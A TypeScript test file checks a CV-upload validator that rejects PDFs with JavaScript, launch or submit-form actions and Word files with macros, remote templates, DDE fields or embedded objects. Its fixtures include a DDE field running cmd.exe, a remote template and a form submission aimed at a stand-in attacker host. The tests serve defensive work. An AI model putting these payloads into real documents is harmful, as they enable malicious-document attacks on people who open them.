import { describe, expect, it } from "vitest";
import { inspectCvFile } from "@/lib/file-check";
import { doc, docx, pdf, pdfWithObjectStream, zip } from "./helpers/files";

describe("inspectCvFile", () => {
  it("accepts a plain PDF", () => {
    expect(inspectCvFile(pdf(), "pdf")).toEqual({ ok: true, kind: "pdf" });
  });

  it("rejects PDFs with JavaScript, launch actions or attachments", () => {
    for (const bad of ["/OpenAction << /S /JavaScript /JS (app.alert(1)) >>", "/AA << /O << /S /Launch >> >>", "/Names << /EmbeddedFiles 3 0 R >>"]) {
      expect(inspectCvFile(pdf(bad), "pdf").ok).toBe(false);
    }
  });

  it("decodes #xx escapes in PDF names before checking", () => {
    expect(inspectCvFile(pdf("/S /J#61vaScript"), "pdf").ok).toBe(false);
  });

  it("rejects a truncated PDF", () => {
    const b = pdf();
    expect(inspectCvFile(b.subarray(0, b.length - 8), "pdf").ok).toBe(false);
  });

  it("accepts a DOCX and rejects macro-enabled or non-Word ZIPs", () => {
    expect(inspectCvFile(docx(), "docx")).toEqual({ ok: true, kind: "docx" });
    expect(inspectCvFile(docx(["word/vbaProject.bin"]), "docx").ok).toBe(false);
    expect(inspectCvFile(docx(["word/activeX/activeX1.xml"]), "docx").ok).toBe(false);
    expect(inspectCvFile(docx(["payload.exe"]), "docx").ok).toBe(false);
    expect(inspectCvFile(zip(["[Content_Types].xml", "xl/workbook.xml"]), "docx").ok).toBe(false);
    expect(inspectCvFile(zip(["readme.txt", "a".repeat(80)]), "docx").ok).toBe(false);
  });

  it("accepts a DOC and rejects one with VBA macros", () => {
    expect(inspectCvFile(doc(), "doc")).toEqual({ ok: true, kind: "doc" });
    expect(inspectCvFile(doc(["Macros", "_VBA_PROJECT"]), "doc").ok).toBe(false);
  });

  it("rejects files whose contents don't match the extension", () => {
    expect(inspectCvFile(pdf(), "docx").ok).toBe(false);
    expect(inspectCvFile(docx(), "pdf").ok).toBe(false);
    expect(inspectCvFile(Buffer.from("MZ" + "\0".repeat(200)), "pdf").ok).toBe(false);
    expect(inspectCvFile(Buffer.from("<html><script>alert(1)</script></html>".padEnd(100)), "doc").ok).toBe(false);
  });

  it("rejects tiny files", () => {
    expect(inspectCvFile(Buffer.from("%PDF-1.4"), "pdf").ok).toBe(false);
  });

  it("looks inside compressed PDF object streams, and refuses auto-submitting forms", () => {
    expect(inspectCvFile(pdfWithObjectStream("1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj"), "pdf").ok).toBe(true);
    expect(inspectCvFile(pdfWithObjectStream("1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"), "pdf").ok).toBe(false);
    expect(inspectCvFile(pdfWithObjectStream("1 0 obj << /OpenAction << /S /SubmitForm /F (https://evil.example.test) >> >> endobj"), "pdf").ok).toBe(false);
    // Links in a resume are fine.
    expect(inspectCvFile(pdf("<< /A << /S /URI /URI (https://linkedin.com/in/test) >> >>"), "pdf").ok).toBe(true);
  });

  it("refuses a PDF whose streams would decompress past the budget", () => {
    expect(inspectCvFile(pdfWithObjectStream(" ".repeat(30 * 1024 * 1024)), "pdf").ok).toBe(false);
  });

  const word = (parts: Record<string, string>) =>
    zip({ "[Content_Types].xml": "<Types/>", "_rels/.rels": "<Relationships/>", "word/document.xml": "<w:document><w:body><w:p><w:r><w:t>SAP FICO, DDE experience</w:t></w:r></w:p></w:body></w:document>", ...parts }, { deflate: true });

  it("reads compressed DOCX parts: refuses remote templates and DDE fields, allows ordinary links", () => {
    expect(inspectCvFile(word({}), "docx")).toEqual({ ok: true, kind: "docx" });
    const link = `<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://linkedin.com/in/test" TargetMode="External"/></Relationships>`;
    expect(inspectCvFile(word({ "word/_rels/document.xml.rels": link }), "docx").ok).toBe(true);
    const template = `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example.test/t.dotm" TargetMode="External"/></Relationships>`;
    expect(inspectCvFile(word({ "word/_rels/settings.xml.rels": template }), "docx").ok).toBe(false);
    const dde = `<w:document><w:body><w:p><w:r><w:instrText> DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r></w:p></w:body></w:document>`;
    expect(inspectCvFile(word({ "word/document.xml": dde }), "docx").ok).toBe(false);
    expect(inspectCvFile(word({ "word/embeddings/oleObject1.bin": "x" }), "docx").ok).toBe(false);
  });
});
